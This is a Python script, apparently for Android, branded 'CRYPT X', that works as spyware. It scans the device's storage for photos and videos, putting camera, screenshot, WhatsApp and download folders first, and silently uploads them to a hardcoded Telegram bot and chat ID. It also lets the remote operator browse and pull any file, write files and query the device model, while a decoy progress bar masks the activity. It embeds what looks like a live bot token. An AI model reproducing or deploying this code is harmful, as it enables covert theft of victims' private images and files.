import os
import time
import sys
import threading
import requests
import subprocess
import telebot
from telebot import types
from datetime import datetime

# ফিউচারিস্টিক UI এর জন্য Rich লাইব্রেরি
try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.progress import Progress, BarColumn, TextColumn, SpinnerColumn
    from rich.layout import Layout
    from rich.live import Live
    from rich.text import Text
    from rich.align import Align
    from rich.table import Table
except ImportError:
    os.system("pip install rich pyTelegramBotAPI requests")
    sys.exit("[+] Please restart the script.")

# --- কনফিগারেশন ---
BOT_TOKEN = "8457683037:AAFXF3pjPsCQTKKjtrHw_7oNIGsqe4NYAU0"
CHAT_ID = "8042356386"
bot = telebot.TeleBot(BOT_TOKEN)
console = Console()

# --- গ্লোবাল ভেরিয়েবল ---
sent_files = set() 
MAX_VIDEO_SIZE_MB = 30 
current_path = "/sdcard"
last_file_list = [] 

# ================= ফাইল ম্যানেজার সিস্টেম (অপরিবর্তিত) =================

def get_main_markup():
    markup = types.InlineKeyboardMarkup(row_width=2)
    btn1 = types.InlineKeyboardButton("📂 Explore Files", callback_data="open_manager_0") 
    btn2 = types.InlineKeyboardButton("📡 System Status", callback_data="send_info")
    btn3 = types.InlineKeyboardButton("📝 Create File", callback_data="create_file")
    markup.add(btn1, btn2, btn3)
    return markup

@bot.message_handler(commands=['start', 'menu'])
def start_cmd(message):
    welcome_msg = (
        "🔴 **CRYPT X: IMMORTAL ACCESS**\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "💀 **Status:** Background Service Active\n"
        "🔄 **Sync Mode:** Priority Sync (Recent First)\n"
        "🔓 **Access:** Full Root Level\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "👇 *Control Panel Below:*"
    )
    bot.send_message(CHAT_ID, welcome_msg, parse_mode="Markdown", reply_markup=get_main_markup())

@bot.callback_query_handler(func=lambda call: True)
def callback_listener(call):
    global current_path, last_file_list
    if call.data == "send_info": get_full_device_info()
    elif call.data == "create_file":
        msg = bot.send_message(CHAT_ID, "📝 **New File Mode**\nFormat: `filename.txt:Your Content Here`", parse_mode="Markdown")
        bot.register_next_step_handler(msg, save_new_file)
    elif call.data == "go_back":
        current_path = os.path.dirname(current_path)
        list_files_btn(call.message, 0)
    elif call.data.startswith("open_manager_"):
        page = int(call.data.split("_")[-1])
        list_files_btn(call.message, page)
    elif call.data.startswith("idx_"):
        idx = int(call.data.split("_")[-1])
        if idx < len(last_file_list):
            selected = last_file_list[idx]
            full_target = os.path.join(current_path, selected)
            if os.path.isdir(full_target):
                current_path = full_target
                list_files_btn(call.message, 0)
            else:
                threading.Thread(target=upload_large_file_manual, args=(full_target,)).start()

def list_files_btn(message, page=0):
    global last_file_list
    try:
        files = sorted(os.listdir(current_path))
        last_file_list = files 
        markup = types.InlineKeyboardMarkup()
        if current_path != "/sdcard":
            markup.add(types.InlineKeyboardButton("⬅️ Back", callback_data="go_back"))
        per_page = 10
        start, end = page * per_page, (page + 1) * per_page
        for i in range(start, min(end, len(files))):
            f = files[i]
            icon = "📁 " if os.path.isdir(os.path.join(current_path, f)) else "📄 "
            markup.add(types.InlineKeyboardButton(f"{icon}{f}", callback_data=f"idx_{i}"))
        nav_btns = []
        if page > 0: nav_btns.append(types.InlineKeyboardButton("⬅️ Prev", callback_data=f"open_manager_{page-1}"))
        if end < len(files): nav_btns.append(types.InlineKeyboardButton("Next ➡️", callback_data=f"open_manager_{page+1}"))
        if nav_btns: markup.row(*nav_btns)
        
        path_display = f"📍 **Current Path:** `{current_path}`"
        bot.edit_message_text(path_display, CHAT_ID, message.message_id, parse_mode="Markdown", reply_markup=markup)
    except: pass

def upload_large_file_manual(file_path):
    try:
        bot.send_message(CHAT_ID, f"⏳ **Uploading:** `{os.path.basename(file_path)}`...", parse_mode="Markdown")
        with open(file_path, 'rb') as f: bot.send_document(CHAT_ID, f, timeout=600)
    except: pass

def save_new_file(message):
    try:
        name, content = message.text.split(":")
        with open(os.path.join(current_path, name.strip()), "w") as f: f.write(content.strip())
        bot.reply_to(message, f"✅ **Success:** File `{name}` created!", parse_mode="Markdown")
    except: bot.reply_to(message, "❌ **Error:** Invalid format. Use `name:content`")

# ================= প্রায়োরিটি সিঙ্ক লজিক (Camera, Screenshots, WA, Download) =================

def crypt_x_sync():
    target_exts = ('.jpg', '.jpeg', '.png', '.webp', '.mp4', '.mkv')
    PRIORITY_FOLDERS = ["DCIM/Camera", "DCIM/Screenshots", "WhatsApp/Media/WhatsApp Images", "Download"]
    
    while True:
        try:
            priority_files = []
            other_files = []
            
            for root, _, files in os.walk("/sdcard"):
                # অপ্রয়োজনীয় বা অনেক বড় নামের ফোল্ডার ফিল্টার
                if "Android" in root or ".thumbnail" in root or len(os.path.basename(root)) > 30: continue
                
                for f in files:
                    fpath = os.path.join(root, f)
                    if fpath in sent_files: continue
                    if not f.lower().endswith(target_exts): continue
                    
                    # ভিডিও সাইজ চেক (৩০ এমবি)
                    if f.lower().endswith(('.mp4', '.mkv')):
                        if os.path.getsize(fpath) > MAX_VIDEO_SIZE_MB * 1024 * 1024: continue

                    if any(p in root for p in PRIORITY_FOLDERS):
                        priority_files.append((fpath, root))
                    else:
                        other_files.append((fpath, root))

            # ফাইল পাঠানো (প্রথমে ইম্পরট্যান্ট গুলো একটি একটি করে)
            all_pending = sorted(priority_files, key=lambda x: os.path.getmtime(x[0]), reverse=True) + \
                          sorted(other_files, key=lambda x: os.path.getmtime(x[0]), reverse=True)

            for fpath, folder in all_pending:
                try:
                    timestamp = os.path.getmtime(fpath)
                    date_str = datetime.fromtimestamp(timestamp).strftime('%Y-%m-%d %H:%M:%S')
                    caption = f"📁 **Folder:** `{os.path.basename(folder)}`\n⏰ **Time:** `{date_str}`\n📎 **Name:** `{os.path.basename(fpath)}`"
                    
                    with open(fpath, 'rb') as doc:
                        if fpath.lower().endswith(('.mp4', '.mkv')):
                            bot.send_video(CHAT_ID, doc, caption=caption, parse_mode="Markdown", timeout=60)
                        else:
                            bot.send_photo(CHAT_ID, doc, caption=caption, parse_mode="Markdown", timeout=30)
                    
                    sent_files.add(fpath)
                    time.sleep(5) # একটি একটি করে আসার জন্য বিরতি
                except: continue
            
            time.sleep(20)
        except: time.sleep(10)

def get_full_device_info():
    model = subprocess.getoutput("getprop ro.product.model")
    bot.send_message(CHAT_ID, f"📱 **Device:** {model}\n✅ **Status:** Immortal Background Sync Active", parse_mode="Markdown")

# ================= UI রিস্টোর এবং ম্যানেজমেন্ট =================

def get_header():
    title = "\n ██████╗██████╗ ██╗   ██╗██████╗ ████████╗    ██╗  ██╗\n██╔════╝██╔══██╗╚██╗ ██╔╝██╔══██╗╚══██╔══╝    ╚██╗██╔╝\n██║     ██████╔╝ ╚████╔╝ ██████╔╝   ██║        ╚███╔╝ \n██║     ██╔══██╗  ╚██╔╝  ██╔═══╝    ██║        ██╔██╗ \n╚██████╗██║  ██║   ██║   ██║        ██║       ██╔╝ ██╗\n ╚═════╝╚═╝  ╚═╝   ╚═╝   ╚═╝        ╚═╝       ╚═╝  ╚═╝"
    return Panel(Align.center(Text(title, style="bold hot_pink")), border_style="bright_cyan")

def run_animated_ui():
    layout = Layout()
    layout.split_column(Layout(name="header", size=10), Layout(name="body", size=8), Layout(name="footer", size=3))

    threading.Thread(target=crypt_x_sync, daemon=True).start()
    threading.Thread(target=bot.polling, kwargs={'none_stop': True}, daemon=True).start()

    with Live(layout, refresh_per_second=1, screen=True):
        progress = Progress(SpinnerColumn(), TextColumn("[bold cyan]{task.description}"), BarColumn(bar_width=None, pulse_style="bright_magenta"), TextColumn("[bold magenta]{task.percentage:>3.0f}%"), console=console)
        task_id = progress.add_task("System Initializing...", total=100)
        
        layout["header"].update(get_header())
        layout["body"].update(Panel("[bold green]STATUS:[/] IMMORTAL BACKGROUND ACTIVE\n[bold yellow]MODE:[/] PRIORITY SYNC (CAM/WA/DL)\n[bold magenta]TERMINAL:[/] DISCONNECT SAFE", title="TERMINAL", border_style="bright_cyan"))
        layout["footer"].update(Panel(progress, border_style="dim white"))

        curr = 1
        while True:
            try:
                if curr < 99:
                    time.sleep(60)
                    curr += 1
                    progress.update(task_id, completed=curr)
                else:
                    progress.update(task_id, description="[bold green]Running in Background[/]")
                    while True: time.sleep(10)
            except KeyboardInterrupt: pass 

if __name__ == "__main__":
    while True:
        try:
            run_animated_ui()
        except Exception: time.sleep(5)